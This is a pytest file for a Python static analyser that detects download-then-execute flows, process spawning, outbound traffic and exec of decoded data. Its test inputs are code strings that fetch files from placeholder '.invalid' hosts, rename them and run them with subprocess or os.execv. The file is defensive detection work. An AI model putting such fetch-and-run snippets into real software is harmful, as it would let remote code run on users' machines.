"""What a file downloads and then runs, through helpers, renames and odd arguments (`analysis/python/execution_flows.py`)."""

from __future__ import annotations

import pytest

from cordon_scanner.analysis.python.pyast import PythonAnalyzer

URL = "'http://x.invalid/a'"


class _Kit:
    @staticmethod
    def capabilities(source: str) -> list[tuple[str, int]]:
        return [(hit.capability.name, hit.line) for hit in PythonAnalyzer.analyse(source)]


class TestFetchThenRun:
    def test_a_download_saved_as_a_program_renamed_and_started_is_a_fetched_executable_run(
        self,
    ) -> None:
        source = (
            "import os, subprocess, urllib.request\n"
            f"urllib.request.urlretrieve({URL}, 'main.exe')\n"
            "os.rename('main.exe', 'm.exe')\n"
            "subprocess.run(['m.exe'])\n"
        )
        assert ("FETCH_EXEC", 4) in _Kit.capabilities(source)

    def test_a_download_started_by_name_with_an_exec_call_is_not_a_file_it_wrote_as_a_program(
        self,
    ) -> None:
        source = (
            "import os, urllib.request\n"
            f"urllib.request.urlretrieve({URL}, 'tool')\n"
            "os.execv('/bin/sh', ['sh', 'tool'])\n"
        )
        assert ("SPAWN", 3) in _Kit.capabilities(source)

    def test_an_interpreter_started_with_only_flags_runs_no_downloaded_script(self) -> None:
        source = (
            "import subprocess, urllib.request\n"
            f"urllib.request.urlretrieve({URL}, 'x')\n"
            "subprocess.run(['python', '-u'])\n"
        )
        assert "FETCH_EXEC" not in [name for name, _ in _Kit.capabilities(source)]

    def test_a_spawn_with_no_arguments_is_a_spawn_and_nothing_more(self) -> None:
        assert _Kit.capabilities("import os\nos.execv()\n") == [("SPAWN", 2)]


class TestHelpers:
    @pytest.mark.parametrize(
        "source",
        [
            "import requests, subprocess\ndef fetch(u):\n    return requests.get(u).text\n"
            "def save(p, d):\n    open(p, 'w').write(d)\ndef run(c):\n    subprocess.run(c)\n"
            f"save('tool.sh', fetch({URL}))\nrun(['sh', 'tool.sh'])\n",
            "import requests, subprocess\ndef save(p):\n    with open(p, 'wb') as f:\n"
            f"        f.write(requests.get({URL}).content)\n"
            "def run(c):\n    subprocess.run(c)\nsave('tool.sh')\nrun(['sh', 'tool.sh'])\n",
            "import requests, subprocess\ndef save(p):\n    f = open(p, 'wb')\n"
            f"    f.write(requests.get({URL}).content)\n"
            "def fetch(u):\n    data = requests.get(u).text\n    return data\n"
            "def w(p, d):\n    f = open(p, 'w')\n    f.write(d)\n"
            "def run(c):\n    subprocess.run(c)\nw('t.sh', fetch('http://y.invalid'))\n"
            "save('u.sh')\nrun(['sh', 't.sh'])\n",
            "import requests, subprocess\ndef w(p, d):\n    open(p, 'w').write(d)\n"
            "def run(c):\n    subprocess.run(c)\nrequests.get('http://x.invalid')\n"
            "w('t.sh', 'echo hi')\nrun(['sh', 't.sh'])\n",
        ],
    )
    def test_a_download_written_and_started_through_helpers_is_still_read_without_failing(
        self, source: str
    ) -> None:
        names = [name for name, _ in _Kit.capabilities(source)]
        assert "SPAWN" in names
        assert "EGRESS" in names


class TestSourceFreeCommands:
    @pytest.mark.parametrize(
        ("source", "safe"),
        [
            ("import os, sys\nos.system(sys.executable + ' -c pass')\n", True),
            ("import os, sys\nos.system('%s -c pass' % (sys.executable,))\n", True),
            ("import os, sys\nos.system('%s' % [sys.executable])\n", True),
            ("import os, sys\nos.execv(sys.executable, [sys.executable, '-c', 'pass'])\n", True),
            ("import subprocess, sys\nsubprocess.run((sys.executable, '-c', 'pass'))\n", True),
            ("import subprocess\nsubprocess.run()\n", False),
            ("import os, sys\nos.system(sys.argv[1])\n", False),
            ("import os\nos.system(f'{input()} x')\n", False),
            ("import subprocess\nsubprocess.run(['sh', 'run.cmd', *rest])\n", False),
        ],
    )
    def test_a_command_made_only_of_the_interpreter_and_literals_is_provably_source_free(
        self, source: str, safe: bool
    ) -> None:
        assert bool(PythonAnalyzer.safe_spawn_lines(source)) is safe


class TestWrittenCode:
    def test_a_text_that_does_not_decode_is_not_read_as_code(self) -> None:
        source = "import base64\nopen('x.py', 'w').write(base64.b64decode('!!!!'))\n"
        assert [name for name, _ in _Kit.capabilities(source)] == ["DECODE"]

    def test_code_written_from_a_text_that_is_not_base64_is_not_read(self) -> None:
        for source in (
            "import base64\nexec(base64.b64decode('//8='))\n",
            "import base64\nexec(base64.urlsafe_b64decode('__8='))\n",
            "import base64\nexec(base64.b64decode('abcde'))\n",
        ):
            assert "EXECUTE" in [name for name, _ in _Kit.capabilities(source)]

    def test_a_tuple_of_literals_given_to_exec_is_source_free(self) -> None:
        assert _Kit.capabilities("exec(('a', 'b'))\n") == [("EXECUTE", 1)]
